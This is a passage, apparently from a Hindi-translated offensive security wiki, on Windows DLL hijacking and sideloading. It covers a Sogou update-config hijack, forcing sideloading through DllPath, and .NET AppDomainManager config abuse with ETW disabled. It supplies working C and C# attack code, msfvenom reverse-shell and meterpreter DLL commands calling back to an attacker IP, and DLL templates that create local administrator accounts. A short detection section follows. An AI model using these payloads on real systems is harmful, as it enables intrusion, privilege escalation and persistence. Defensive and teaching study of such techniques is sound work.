दूर से प्राप्त **एसेट कॉन्फ़िगरेशन**, केवल निष्पादन योग्य अपडेट मेनिफ़ेस्ट ही नहीं, यह भी तय कर सकती है कि क्लाइंट डाउनलोड की गई फ़ाइलें कहाँ सहेजेगा। Windows Sogou Input Method के प्रभावित 16.10 से पहले के संस्करणों में, `SGTool.exe --appid=scdreg -update` HTTP पर ब्रांडेड-डिक्शनरी आइकन कॉन्फ़िगरेशन प्राप्त करता था। प्रतिक्रिया में `SGTool.exe` में एम्बेड की गई कुंजी और IV के साथ AES-256-CBC का उपयोग किया गया था, इसलिए एन्क्रिप्शन ने सर्वर को प्रमाणित नहीं किया। DNS रिज़ॉल्यूशन या HTTP प्रतिक्रिया को नियंत्रित करने वाला हमलावर बदला हुआ एन्क्रिप्टेड कॉन्फ़िगरेशन दे सकता था। इसके डाउनलोड URL, मेल खाने वाले `md5` मान और `icon` गंतव्य फ़ील्ड एक साथ बदले जा सकते थे; चेकसम हमलावर की चुनी हुई फ़ाइलों को सत्यापित करता था, न कि उनके विक्रेता-स्रोत को।<sup>[[36]](#references)</sup>

**कॉन्फ़िगरेशन फ़ील्ड → सहेजी गई फ़ाइल → निष्पादन ट्रिगर** का पता लगाएँ। इस मामले में, जाली आइकन एंट्रियों ने एक हस्ताक्षरित निष्पादन योग्य फ़ाइल को `\SogouInput\Components\SogouComMgr.exe` के रूप में और एक DLL को `\SogouInput\Components\libcef.dll` के रूप में सहेजा। बाद में किसी कंपोनेंट को इंस्टॉल या लोड करने पर बदला हुआ मैनेजर लॉन्च हुआ, जिसने पास की DLL लोड की। वैकल्पिक रूप से, वैध मैनेजर `-invoke BizCenterComBundle BizCenterCom` को संभालते समय संस्करणयुक्त `\Components\biz_center\<version_number>\` डायरेक्टरी से स्टेज किए गए हेल्पर एक्ज़ीक्यूटेबल को लॉन्च कर सकता था; इसके बाद हेल्पर ने पास की DLL को साइडलोड किया। इन तरीकों का एक साथ उपयोग नहीं किया जा सकता: पहला उस मैनेजर को बदल देता है जिसकी दूसरे तरीके को ज़रूरत होती है। दोनों एप्लिकेशन को बाधित कर सकते हैं, और कंपोनेंट का नया संस्करण स्टेज की गई संस्करणयुक्त डायरेक्टरी को बायपास कर सकता है। निष्पादन कंपोनेंट के संदर्भ में होता है, अपने-आप उन्नत विशेषाधिकारों के साथ नहीं। संबंधित अनऑथेंटिकेटेड मेटाडेटा/चेकसम सीमा के लिए, [ऑटो-अपडेटर हाइजैकिंग](../abusing-auto-updaters-and-ipc.md#2-hijacking-the-update-channel-to-run-code-as-system) देखें।<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="forcing-sideloading-via-rtl_user_process_parametersdllpath"></span>RTL_USER_PROCESS_PARAMETERS.DllPath के ज़रिए साइडलोडिंग को बाध्य करना

नव-निर्मित प्रक्रिया के DLL खोज पथ को नियत रूप से प्रभावित करने का एक उन्नत तरीका यह है कि ntdll के नेटिव API से प्रक्रिया बनाते समय RTL_USER_PROCESS_PARAMETERS में DllPath फ़ील्ड सेट किया जाए। यहाँ हमलावर-नियंत्रित डायरेक्टरी देने पर, जो टार्गेट प्रक्रिया किसी इंपोर्ट की गई DLL को नाम से हल करती है (निरपेक्ष पथ का उपयोग किए बिना और सुरक्षित लोडिंग फ़्लैग का उपयोग किए बिना), उसे उस डायरेक्टरी से दुर्भावनापूर्ण DLL लोड करने के लिए बाध्य किया जा सकता है।

मुख्य विचार
- RtlCreateProcessParametersEx से प्रक्रिया पैरामीटर बनाएँ और एक कस्टम DllPath दें, जो आपके नियंत्रण वाले फ़ोल्डर की ओर इंगित करे (उदाहरण के लिए, वह डायरेक्टरी जहाँ आपका ड्रॉपर/अनपैकर मौजूद है)।
- RtlCreateUserProcess से प्रक्रिया बनाएँ। जब टार्गेट बाइनरी किसी DLL को नाम से हल करेगी, तो लोडर समाधान के दौरान दिए गए DllPath को देखेगा, जिससे विश्वसनीय साइडलोडिंग संभव होगी—भले ही दुर्भावनापूर्ण DLL टार्गेट EXE के साथ उसी डायरेक्टरी में न हो।

Notes/limitations
- यह बनाई जा रही चाइल्ड प्रक्रिया को प्रभावित करता है; यह SetDllDirectory से अलग है, जो केवल मौजूदा प्रक्रिया को प्रभावित करता है।
- टार्गेट को किसी DLL को नाम से इंपोर्ट या LoadLibrary करना होगा (निरपेक्ष पथ का उपयोग किए बिना और LOAD_LIBRARY_SEARCH_SYSTEM32/SetDefaultDllDirectories का उपयोग किए बिना)।
- KnownDLLs और हार्डकोड किए गए निरपेक्ष पथों को हाइजैक नहीं किया जा सकता। फ़ॉरवर्ड किए गए एक्सपोर्ट और SxS प्राथमिकता-क्रम बदल सकते हैं।

न्यूनतम C उदाहरण (ntdll, वाइड स्ट्रिंग, सरलीकृत त्रुटि प्रबंधन):

<details>
<summary>पूरा C उदाहरण: RTL_USER_PROCESS_PARAMETERS.DllPath के ज़रिए DLL साइडलोडिंग को बाध्य करना</summary>

```c
#include <windows.h>
#include <winternl.h>
#pragma comment(lib, "ntdll.lib")

// Prototype (not in winternl.h in older SDKs)
typedef NTSTATUS (NTAPI *RtlCreateProcessParametersEx_t)(
    PRTL_USER_PROCESS_PARAMETERS *pProcessParameters,
    PUNICODE_STRING ImagePathName,
    PUNICODE_STRING DllPath,
    PUNICODE_STRING CurrentDirectory,
    PUNICODE_STRING CommandLine,
    PVOID Environment,
    PUNICODE_STRING WindowTitle,
    PUNICODE_STRING DesktopInfo,
    PUNICODE_STRING ShellInfo,
    PUNICODE_STRING RuntimeData,
    ULONG Flags
);

typedef NTSTATUS (NTAPI *RtlCreateUserProcess_t)(
    PUNICODE_STRING NtImagePathName,
    ULONG Attributes,
    PRTL_USER_PROCESS_PARAMETERS ProcessParameters,
    PSECURITY_DESCRIPTOR ProcessSecurityDescriptor,
    PSECURITY_DESCRIPTOR ThreadSecurityDescriptor,
    HANDLE ParentProcess,
    BOOLEAN InheritHandles,
    HANDLE DebugPort,
    HANDLE ExceptionPort,
    PRTL_USER_PROCESS_INFORMATION ProcessInformation
);

static void DirFromModule(HMODULE h, wchar_t *out, DWORD cch) {
    DWORD n = GetModuleFileNameW(h, out, cch);
    for (DWORD i=n; i>0; --i) if (out[i-1] == L'\\') { out[i-1] = 0; break; }
}

int wmain(void) {
    // Target Microsoft-signed, DLL-hijackable binary (example)
    const wchar_t *image = L"\\??\\C:\\Program Files\\Windows Defender Advanced Threat Protection\\SenseSampleUploader.exe";

    // Build custom DllPath = directory of our current module (e.g., the unpacked archive)
    wchar_t dllDir[MAX_PATH];
    DirFromModule(GetModuleHandleW(NULL), dllDir, MAX_PATH);

    UNICODE_STRING uImage, uCmd, uDllPath, uCurDir;
    RtlInitUnicodeString(&uImage, image);
    RtlInitUnicodeString(&uCmd, L"\"C:\\Program Files\\Windows Defender Advanced Threat Protection\\SenseSampleUploader.exe\"");
    RtlInitUnicodeString(&uDllPath, dllDir);      // Attacker-controlled directory
    RtlInitUnicodeString(&uCurDir, dllDir);

    RtlCreateProcessParametersEx_t pRtlCreateProcessParametersEx =
        (RtlCreateProcessParametersEx_t)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlCreateProcessParametersEx");
    RtlCreateUserProcess_t pRtlCreateUserProcess =
        (RtlCreateUserProcess_t)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlCreateUserProcess");

    RTL_USER_PROCESS_PARAMETERS *pp = NULL;
    NTSTATUS st = pRtlCreateProcessParametersEx(&pp, &uImage, &uDllPath, &uCurDir, &uCmd,
                                                NULL, NULL, NULL, NULL, NULL, 0);
    if (st < 0) return 1;

    RTL_USER_PROCESS_INFORMATION pi = {0};
    st = pRtlCreateUserProcess(&uImage, 0, pp, NULL, NULL, NULL, FALSE, NULL, NULL, &pi);
    if (st < 0) return 1;

    // Resume main thread etc. if created suspended (not shown here)
    return 0;
}
```

</details>

परिचालन उपयोग का उदाहरण
- अपने DllPath डायरेक्टरी में दुर्भावनापूर्ण xmllite.dll रखें (जो आवश्यक फ़ंक्शन एक्सपोर्ट करती हो या वास्तविक DLL को प्रॉक्सी करती हो)।
- ऊपर दी गई तकनीक का उपयोग करके ऐसा हस्ताक्षरित बाइनरी लॉन्च करें, जिसके xmllite.dll को नाम से खोजने के बारे में ज्ञात हो। लोडर दिए गए DllPath के ज़रिए इंपोर्ट को हल करता है और आपकी DLL को साइडलोड करता है।

इस तकनीक को वास्तविक घटनाओं में बहु-चरणीय साइडलोडिंग चेन चलाने के लिए देखा गया है: एक शुरुआती लॉन्चर हेल्पर DLL डालता है, जो फिर कस्टम DllPath के साथ Microsoft-हस्ताक्षरित, हाइजैक किए जा सकने वाले बाइनरी को लॉन्च करता है, ताकि स्टेजिंग डायरेक्टरी से हमलावर की DLL लोड कराई जा सके।<sup>[[6]](#references)</sup>


### <span class="translation-source-anchor" id="net-appdomainmanager-hijacking-via-execonfig"></span>`.exe.config` के ज़रिए .NET AppDomainManager हाइजैकिंग

**.NET Framework** टार्गेट के लिए, एप्लिकेशन की पास वाली **`.exe.config`** फ़ाइल का दुरुपयोग करके, मेमोरी पैच किए बिना **`Main()` से पहले** साइडलोडिंग की जा सकती है। केवल Win32 DLL खोज-क्रम पर निर्भर रहने के बजाय, हमलावर एक वैध .NET EXE को दुर्भावनापूर्ण कॉन्फ़िगरेशन और हमलावर-नियंत्रित एक या अधिक असेंबली के साथ रखता है।

चेन कैसे काम करती है:<sup>[[15]](#references)[[22]](#references)</sup>
1. होस्ट EXE शुरू होता है और **CLR `<exe>.config` पढ़ता है**।
2. कॉन्फ़िग **`<appDomainManagerAssembly>`** और **`<appDomainManagerType>`** सेट करता है, ताकि रनटाइम हमलावर के नियंत्रण वाला `AppDomainManager` इंस्टैंशिएट करे।
3. दुर्भावनापूर्ण मैनेजर को विश्वसनीय होस्ट प्रक्रिया के भीतर **`Main()` से पहले निष्पादन** मिलता है।
4. वही कॉन्फ़िग CLR को पहले स्थानीय असेंबली खोजने के लिए बाध्य कर सकता है (उदाहरण के लिए `InitInstall.dll`, `Updater.dll`, `uevmonitor.dll`) और इनलाइन पैचिंग के बिना रनटाइम सत्यापन/टेलीमेट्री को कमज़ोर कर सकता है।

अभियान-शैली का पैटर्न (निर्देश/CLR संस्करण के अनुसार सटीक नेस्टिंग अलग हो सकती है):

```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="Updater" />
    <appDomainManagerType value="MyAppDomainManager" />
    <assemblyBinding xmlns="urn:schemas-microsoft-com:asm.v1">
      <probing privatePath="." />
      <publisherPolicy apply="no" />
    </assemblyBinding>
    <bypassTrustedAppStrongNames enabled="true" />
    <etwEnable enabled="false" />
  </runtime>
  <startup>
    <requiredRuntime version="v4.0.30319" safemode="true" />
  </startup>
</configuration>
```

यह क्यों उपयोगी है:
- **`<probing privatePath="."/>`** असेंबली रिज़ॉल्यूशन को एप्लिकेशन डायरेक्टरी में रखता है, जिससे फ़ोल्डर एक अनुमानित साइडलोडिंग सतह बन जाता है।<sup>[[18]](#references)</sup>
- **`<appDomainManagerAssembly>` + `<appDomainManagerType>`** CLR इनिशियलाइज़ेशन के दौरान निष्पादन को हमलावर के कोड में ले जाते हैं, इससे पहले कि वैध ऐप का लॉजिक चले।<sup>[[16]](#references)[[17]](#references)</sup>
- **`<bypassTrustedAppStrongNames enabled="true"/>`** फ़ुल-ट्रस्ट ऐप को स्ट्रॉन्ग-नेम सत्यापन विफल हुए बिना अहस्ताक्षरित या छेड़छाड़ की गई असेंबली लोड करने दे सकता है।<sup>[[19]](#references)</sup>
- **`<publisherPolicy apply="no"/>`** नई असेंबली पर पब्लिशर-पॉलिसी रीडायरेक्ट से बचाता है।<sup>[[20]](#references)</sup>
- **`<requiredRuntime ... safemode="true"/>`** रनटाइम चयन को अधिक नियतात्मक बनाता है।<sup>[[21]](#references)</sup>
- **`<etwEnable enabled="false"/>`** विशेष रूप से दिलचस्प है, क्योंकि **CLR कॉन्फ़िगरेशन से अपनी ETW दृश्यता बंद कर देता है** , न कि इम्प्लांट द्वारा मेमोरी में `EtwEventWrite` को पैच करने से।

हाल के अभियानों में देखा गया परिचालन पैटर्न:
- चरण 1 में `setup.exe`, `setup.exe.config` और स्थानीय असेंबली रखी जाती हैं।
- चरण 2 में उन्हें विश्वसनीय दिखने वाले **AppData अपडेट** फ़ोल्डर में कॉपी किया जाता है, होस्ट का नाम बदलकर `update.exe` जैसा कुछ रखा जाता है, और उसे **शेड्यूल किए गए टास्क** के ज़रिए फिर से लॉन्च किया जाता है।
- चरण 3 में अंतिम RAT DLL/एक्सपोर्ट लोड करने से पहले निष्पादन संदर्भ (उदाहरण के लिए Task Scheduler से अपेक्षित पैरेंट `svchost.exe`) की पुष्टि की जाती है।

खोज के सुझाव:
- हस्ताक्षरित या अन्यथा वैध **.NET एक्ज़ीक्यूटेबल** , जो उपयोगकर्ता द्वारा लिखे जा सकने वाले स्थानों में संदिग्ध साथ वाली **`.config`** फ़ाइलों के साथ चल रहे हों।
- `.config` फ़ाइलें जिनमें **`appDomainManagerAssembly`**, **`appDomainManagerType`**, **`probing privatePath="."`**, **`bypassTrustedAppStrongNames`**, या **`etwEnable enabled="false"`** हों।
- शेड्यूल किए गए टास्क, जो **`%LOCALAPPDATA%`** या ऐप-विशिष्ट `\bin\update\` डायरेक्टरी से नाम बदले गए अपडेट बाइनरी को फिर से लॉन्च करते हैं।
- पैरेंट/चाइल्ड चेन, जहाँ शेड्यूल किया गया टास्क एक विश्वसनीय .NET होस्ट लॉन्च करता है, जो तुरंत अपनी ही डायरेक्टरी से गैर-विक्रेता असेंबली लोड करता है।

#### <span class="translation-source-anchor" id="exceptions-on-dll-search-order-from-windows-docs"></span>Windows दस्तावेज़ों से DLL खोज क्रम के अपवाद

Windows दस्तावेज़ों में मानक DLL खोज क्रम के कुछ अपवादों का उल्लेख किया गया है:

- जब **ऐसी DLL मिलती है जिसका नाम पहले से मेमोरी में लोड DLL के समान होता है** , तो सिस्टम सामान्य खोज को छोड़ देता है। इसके बजाय, पहले वह रीडायरेक्शन और मेनिफ़ेस्ट की जाँच करता है और फिर मेमोरी में पहले से मौजूद DLL को चुनता है। **इस स्थिति में, सिस्टम DLL की खोज नहीं करता**।
- यदि DLL को Windows के वर्तमान संस्करण के लिए **ज्ञात DLL** के रूप में पहचाना जाता है, तो सिस्टम खोज प्रक्रिया **छोड़कर** ज्ञात DLL के अपने संस्करण और उसकी निर्भर DLL का उपयोग करेगा। रजिस्ट्री कुंजी **HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs** में इन ज्ञात DLL की सूची होती है।
- यदि किसी **DLL की निर्भरताएँ हैं**, तो उन निर्भर DLL की खोज ऐसे की जाती है मानो उन्हें केवल उनके **मॉड्यूल नामों** से दर्शाया गया हो—भले ही शुरुआती DLL की पहचान पूर्ण पथ से की गई हो।

### <span class="translation-source-anchor" id="escalating-privileges"></span>विशेषाधिकार बढ़ाना

**आवश्यकताएँ**:

- ऐसी प्रक्रिया की पहचान करें जो **अलग-अलग विशेषाधिकारों** (क्षैतिज या पार्श्व गति) के तहत चलती हो या चलेगी और जिसमें **DLL मौजूद न हो**।
- सुनिश्चित करें कि उस **DLL** को **खोजे जाने** वाली किसी भी **डायरेक्टरी** में **लिखने की अनुमति** उपलब्ध हो। यह स्थान एक्ज़ीक्यूटेबल की डायरेक्टरी या सिस्टम पथ की कोई डायरेक्टरी हो सकती है।

डिफ़ॉल्ट रूप से इन पूर्वापेक्षाओं का पूरा होना असामान्य है: विशेषाधिकार प्राप्त एक्ज़ीक्यूटेबल में आमतौर पर DLL निर्भरताएँ गुम नहीं होतीं, और सामान्य उपयोगकर्ताओं को आम तौर पर सिस्टम खोज-पथ की डायरेक्टरी में लिखने की अनुमति नहीं होती। फिर भी, गलत कॉन्फ़िगर किए गए परिवेश में ये दोनों स्थितियाँ सामने आ सकती हैं।\
यदि आवश्यकताएँ पूरी होती हैं, तो [UACME](https://github.com/hfiref0x/UACME) प्रोजेक्ट देखें। हालाँकि इसका मुख्य उद्देश्य UAC को बायपास करना है, इसमें Windows के विशिष्ट संस्करणों के लिए DLL हाइजैकिंग के PoC शामिल हैं, जिन्हें अक्सर आपके द्वारा खोजी गई लिखने योग्य डायरेक्टरी के अनुसार ढाला जा सकता है।

ध्यान दें कि आप **किसी फ़ोल्डर में अपनी अनुमतियाँ जाँच सकते हैं** :<sup>[[5]](#references)</sup>

```bash
accesschk.exe -dqv "C:\Python27"
icacls "C:\Python27"
```

और **PATH के सभी फ़ोल्डरों की अनुमतियाँ जाँचें**:

```bash
for %%A in ("%path:;=";"%") do ( cmd.exe /c icacls "%%~A" 2>nul | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo. )
```

आप एक्ज़ीक्यूटेबल के इंपोर्ट और DLL के एक्सपोर्ट भी इस कमांड से जाँच सकते हैं:

```bash
dumpbin /imports C:\path\Tools\putty\Putty.exe
dumpbin /export /path/file.dll
```

**विशेषाधिकार बढ़ाने के लिए DLL हाइजैकिंग का दुरुपयोग कैसे करें**—जब **System Path फ़ोल्डर** में लिखने की अनुमति हो—इसकी पूरी गाइड के लिए देखें:


{{#ref}}
writable-sys-path-dll-hijacking-privesc.md
{{#endref}}

### <span class="translation-source-anchor" id="automated-tools"></span>स्वचालित टूल

[**Winpeas** ](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)जाँचेगा कि क्या आपको सिस्टम PATH के किसी फ़ोल्डर में लिखने की अनुमति है।\
इस भेद्यता का पता लगाने के लिए अन्य उपयोगी स्वचालित टूल हैं **PowerSploit फ़ंक्शन**: _Find-ProcessDLLHijack_, _Find-PathDLLHijack_ और _Write-HijackDll._

### <span class="translation-source-anchor" id="example"></span>उदाहरण

यदि आपको कोई शोषण योग्य स्थिति मिलती है, तो उसका सफलतापूर्वक शोषण करने के लिए सबसे ज़रूरी बातों में से एक यह होगी कि **ऐसी DLL बनाएँ जो कम-से-कम उन सभी फ़ंक्शन को एक्सपोर्ट करे जिन्हें एक्ज़ीक्यूटेबल उससे इंपोर्ट करेगा**। वैसे, ध्यान दें कि DLL हाइजैकिंग [Medium Integrity स्तर से High तक **(UAC को बायपास करके)**](../../authentication-credentials-uac-and-efs/index.html#uac) या [ **High Integrity से SYSTEM तक**](../index.html#from-high-integrity-to-system) विशेषाधिकार बढ़ाने में उपयोगी होती है। इस DLL हाइजैकिंग अध्ययन में **एक मान्य DLL बनाने का तरीका** उदाहरण सहित देखा जा सकता है; यह अध्ययन निष्पादन के लिए DLL हाइजैकिंग पर केंद्रित है: [**https://www.wietzebeukema.nl/blog/hijacking-dlls-in-windows**](https://www.wietzebeukema.nl/blog/hijacking-dlls-in-windows)।\
इसके अलावा, **अगले अनुभाग** में आपको कुछ **बुनियादी DLL कोड** मिल सकते हैं, जो **टेम्पलेट** के रूप में या **बिना आवश्यक फ़ंक्शन एक्सपोर्ट किए DLL बनाने** के लिए उपयोगी हो सकते हैं।

## <span class="translation-source-anchor" id="creating-and-compiling-dlls"></span>**DLL बनाना और कंपाइल करना**

### <span class="translation-source-anchor" id="dll-proxifying"></span>**DLL प्रॉक्सीकरण**

मूल रूप से, **DLL प्रॉक्सी** ऐसा DLL होता है जो **लोड होने पर आपका दुर्भावनापूर्ण कोड चलाने** में सक्षम होता है, साथ ही **उजागर** और **काम** भी करता है, जैसा कि **अपेक्षित** है और **सभी कॉल वास्तविक लाइब्रेरी तक पहुँचाता है**।

[**DLLirant**](https://github.com/redteamsocietegenerale/DLLirant) या [**Spartacus**](https://github.com/Accenture/Spartacus) टूल से आप वास्तव में **एक्ज़ीक्यूटेबल निर्दिष्ट करके लाइब्रेरी चुन सकते हैं** , जिसे आप प्रॉक्सी बनाना चाहते हैं, और **प्रॉक्सी DLL जनरेट** कर सकते हैं; या **DLL निर्दिष्ट** करके **प्रॉक्सी DLL जनरेट** कर सकते हैं।

### **Meterpreter**

**रिवर्स शेल प्राप्त करें (x64):**

```bash
msfvenom -p windows/x64/shell/reverse_tcp LHOST=192.169.0.100 LPORT=4444 -f dll -o msf.dll
```

**मीटरप्रेटर प्राप्त करें (x86):**

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.169.0.100 LPORT=4444 -f dll -o msf.dll
```

**उपयोगकर्ता बनाएँ (x86; मुझे x64 संस्करण नहीं दिखा):**

```bash
msfvenom -p windows/adduser USER=privesc PASS=Attacker@123 -f dll -o msf.dll
```

### <span class="translation-source-anchor" id="your-own"></span>आपका अपना

कई मामलों में, आपके द्वारा कंपाइल किए गए DLL को **विक्टिम प्रोसेस द्वारा इंपोर्ट किए गए हर फ़ंक्शन को एक्सपोर्ट करना** होगा। यदि कोई आवश्यक एक्सपोर्ट मौजूद नहीं है, तो बाइनरी उसे रिज़ॉल्व नहीं कर सकती और एक्सप्लॉइट विफल हो जाता है।

<details>
<summary>C DLL टेम्पलेट (Win10)</summary>

```c
// Tested in Win10
// i686-w64-mingw32-g++ dll.c -lws2_32 -o srrstr.dll -shared
#include <windows.h>
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    switch(dwReason){
        case DLL_PROCESS_ATTACH:
            system("whoami > C:\\users\\username\\whoami.txt");
            WinExec("calc.exe", 0); //This doesn't accept redirections like system
            break;
        case DLL_PROCESS_DETACH:
            break;
        case DLL_THREAD_ATTACH:
            break;
        case DLL_THREAD_DETACH:
            break;
    }
    return TRUE;
}
```

</details>

```c
// For x64 compile with: x86_64-w64-mingw32-gcc windows_dll.c -shared -o output.dll
// For x86 compile with: i686-w64-mingw32-gcc windows_dll.c -shared -o output.dll

#include <windows.h>
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    if (dwReason == DLL_PROCESS_ATTACH){
        system("cmd.exe /k net localgroup administrators user /add");
        ExitProcess(0);
    }
    return TRUE;
}
```

<details>
<summary>उपयोगकर्ता बनाने वाला C++ DLL उदाहरण</summary>

```c
//x86_64-w64-mingw32-g++ -c -DBUILDING_EXAMPLE_DLL main.cpp
//x86_64-w64-mingw32-g++ -shared -o main.dll main.o -Wl,--out-implib,main.a

#include <windows.h>

int owned()
{
  WinExec("cmd.exe /c net user cybervaca Password01 ; net localgroup administrators cybervaca /add", 0);
  exit(0);
  return 0;
}

BOOL WINAPI DllMain(HINSTANCE hinstDLL,DWORD fdwReason, LPVOID lpvReserved)
{
  owned();
  return 0;
}
```

</details>

<details>
<summary>थ्रेड एंट्री वाला वैकल्पिक C DLL</summary>

```c
//Another possible DLL
// i686-w64-mingw32-gcc windows_dll.c -shared -lws2_32 -o output.dll

#include<windows.h>
#include<stdlib.h>
#include<stdio.h>

void Entry (){ //Default function that is executed when the DLL is loaded
    system("cmd");
}

BOOL APIENTRY DllMain (HMODULE hModule, DWORD ul_reason_for_call, LPVOID lpReserved) {
    switch (ul_reason_for_call){
        case DLL_PROCESS_ATTACH:
            CreateThread(0,0, (LPTHREAD_START_ROUTINE)Entry,0,0,0);
            break;
        case DLL_THREAD_ATTACH:
        case DLL_THREAD_DETACH:
        case DLL_PROCESS_DEATCH:
            break;
    }
    return TRUE;
}
```

</details>

### <span class="translation-source-anchor" id="nativeaot-dll-with-export-triggered-initialization"></span>एक्सपोर्ट से ट्रिगर होने वाला इनिशियलाइज़ेशन वाला NativeAOT DLL

एक आत्मनिर्भर **.NET NativeAOT साझा लाइब्रेरी** को स्पष्ट `DllMain` लागू किए बिना, प्लांट किए गए नेटिव DLL के रूप में इस्तेमाल किया जा सकता है। स्थिर C# मेथड को `[UnmanagedCallersOnly(EntryPoint = "...")]` के साथ एक्सपोर्ट करें; जब नेटिव होस्ट इन कंपाइलर-जनरेट किए गए एंट्री पॉइंट में से किसी एक को कॉल करता है, तो NativeAOT मॉड्यूल को इनिशियलाइज़ करता है और एक्सपोर्ट किए गए C# बॉडी से पहले `[ModuleInitializer]` मेथड चलता है। आउटपुट के लिए अलग से इंस्टॉल किए गए .NET रनटाइम की आवश्यकता नहीं होती।<sup>[[26]](#references)[[27]](#references)[[28]](#references)[[29]](#references)</sup>

DLL को अब भी **एक्सपोर्ट नामों और ABI-संगत सिग्नेचर** की आवश्यकता होती है, जिन्हें चुना गया होस्ट वास्तव में कॉल करता है। इनिशियलाइज़ेशन ट्रिगर करने के लिए न्यूनतम स्टब पर्याप्त हो सकते हैं, लेकिन एक्सपोर्ट अनुपस्थित होने से लोडिंग रुक सकती है और गलत सिग्नेचर कॉल को दूषित कर सकता है। होस्ट इंपोर्ट की सूची बनाएँ और आउटपुट का नाम बदलकर होस्ट द्वारा अपेक्षित डिपेंडेंसी नाम रखने से पहले `dumpbin /exports payload.dll` से परिणाम सत्यापित करें।<sup>[[26]](#references)[[28]](#references)</sup>

<details>
<summary>न्यूनतम NativeAOT एक्सपोर्टेड DLL</summary>

```csharp
using System;
using System.IO;
using System.Runtime.CompilerServices;
using System.Runtime.InteropServices;

internal static class Bootstrap
{
    [ModuleInitializer]
    internal static void Start()
    {
        File.WriteAllText(Path.Combine(Path.GetTempPath(), "nativeaot-sideload.txt"),
                          Environment.ProcessPath ?? "loaded");
    }
}

public static class Exports
{
    [UnmanagedCallersOnly(EntryPoint = "LoadLibraryShim")]
    public static nint LoadLibraryShim() => 0;
}
```

</details>

प्रोजेक्ट को एक स्व-निहित Windows नेटिव साझा लाइब्रेरी के रूप में कॉन्फ़िगर करें:<sup>[[26]](#references)[[27]](#references)</sup>

```xml
<PropertyGroup>
  <TargetFramework>net7.0</TargetFramework>
  <PublishAot>true</PublishAot>
  <NativeLib>Shared</NativeLib>
  <SelfContained>true</SelfContained>
  <RuntimeIdentifier>win-x64</RuntimeIdentifier>
</PropertyGroup>
```

```powershell
dotnet publish .\SideloadPoc.csproj -c Release -r win-x64
dumpbin /exports .\bin\Release\net7.0\win-x64\publish\SideloadPoc.dll
Copy-Item .\bin\Release\net7.0\win-x64\publish\SideloadPoc.dll .\<expected-name>.dll
```

नाम बदली हुई DLL को कॉपी किए गए, असुरक्षित एक्ज़ीक्यूटेबल के पास रखें और होस्ट को उस कोड पथ से शुरू करें जो संगत एक्सपोर्ट को कॉल करता है। यह इनिशियलाइज़र तरीका जटिल काम को सीधे `DllMain` में रखने से बचाता है, लेकिन साइडलोड की पूर्वशर्तें अपरिवर्तित रहती हैं: लोडर को निर्भरता को नाम से ढूँढ़ना होगा, एप्लिकेशन डायरेक्टरी चुननी होगी, और उसे पहले KnownDLLs, पहले से लोड किए गए मॉड्यूल, SxS रीडायरेक्शन या प्रतिबंधित `LOAD_LIBRARY_SEARCH_*` फ़्लैग्स के ज़रिए पूरा नहीं करना चाहिए।<sup>[[26]](#references)[[30]](#references)</sup>

पारंपरिक नेटिव टेम्पलेट्स के लिए [Windows C पेलोड](../windows-c-payloads.md) देखें। साइडलोड किया गया पहला चरण बाद में [प्रोसेस हॉलोइंग](../../../reversing/common-api-used-in-malware.md#process-hollowing-aka-runpe) कर सकता है, लेकिन यह DLL रिज़ॉल्यूशन का हिस्सा नहीं, बल्कि एक अलग इंजेक्शन तकनीक है।

## <span class="translation-source-anchor" id="detection-dll-masquerading-library-loads"></span>पहचान: DLL का भेष बदलकर लाइब्रेरी लोड करना

Elastic Defend 9.5.0, लाइब्रेरी-लोड इवेंट में `dll.Ext.defense_evasions: "DLL Hijack: Masquerading"` जानकारी जोड़ता है, जब लोड की गई फ़ाइल Microsoft द्वारा हस्ताक्षरित न हो और उसका फ़ाइलनाम Elastic की Windows/सिस्टम DLL नामों की कैश्ड सूची से मेल खाता हो। इससे फ़ाइलनाम सूची, सिस्टम लोकेशन और हस्ताक्षर का विश्लेषण एंडपॉइंट सेंसर में हो जाता है; इसलिए मुख्य EQL को घटाकर यह किया जा सकता है:<sup>[[26]](#references)</sup>

```text
library where host.os.type == "windows" and event.action == "load" and
  dll.Ext.defense_evasions : "DLL Hijack: Masquerading"
```

इस अतिरिक्त जानकारी को अपने आप में प्रमाण के बजाय एक उच्च-मूल्य वाले जाँच-सूत्र के रूप में लें। विश्वास बढ़ाएँ जब कोई हस्ताक्षरित होस्ट अपने ही **उपयोगकर्ता-लिखने योग्य** डायरेक्टरी से DLL लोड करे, DLL अहस्ताक्षरित/अविश्वसनीय हो, और `dll.Ext.relative_file_creation_time` दिखाए कि उसे लोड होने से कुछ ही समय पहले बनाया गया था। अपवादों का दायरा सटीक प्रकाशक + होस्ट प्रोसेस + इंस्टॉलेशन पथ तक सीमित रखें; मेल खाते DLL नाम को वैश्विक रूप से अनदेखा न करें, क्योंकि वैध इंस्टॉलर और एप्लिकेशन सिस्टम-जैसे नामों वाली निजी लाइब्रेरी भेज सकते हैं।<sup>[[26]](#references)</sup>

ऐसे अतिरिक्त संकेत उपलब्ध न कराने वाले सेंसरों पर, मेल खाते DLL नाम को गैर-सिस्टम लोड पथ, अनुपस्थित/अविश्वसनीय Microsoft हस्ताक्षर और फ़ाइल बनने से लोड होने तक के कम समय-अंतराल के साथ सहसंबंधित करके व्यवहार का अनुमान लगाएँ। इसके लिए DLL नामों की अद्यतन सूची और `%SystemRoot%\\System32`, `SysWOW64`, `WinSxS` तथा अन्य अनुमोदित डिप्लॉयमेंट पथों के लिए सीमित अपवादों की आवश्यकता होती है।<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="case-study-narrator-onecore-tts-localization-dll-hijack-accessibilityats"></span>केस स्टडी: Narrator OneCore TTS स्थानीयकरण DLL हाइजैक (अभिगम्यता/ATs)

Windows Narrator.exe अभी भी शुरू होते समय अनुमानित, भाषा-विशिष्ट स्थानीयकरण DLL को खोजता है, जिसे मनमाना कोड चलाने और स्थायित्व हासिल करने के लिए हाइजैक किया जा सकता है।<sup>[[7]](#references)</sup>

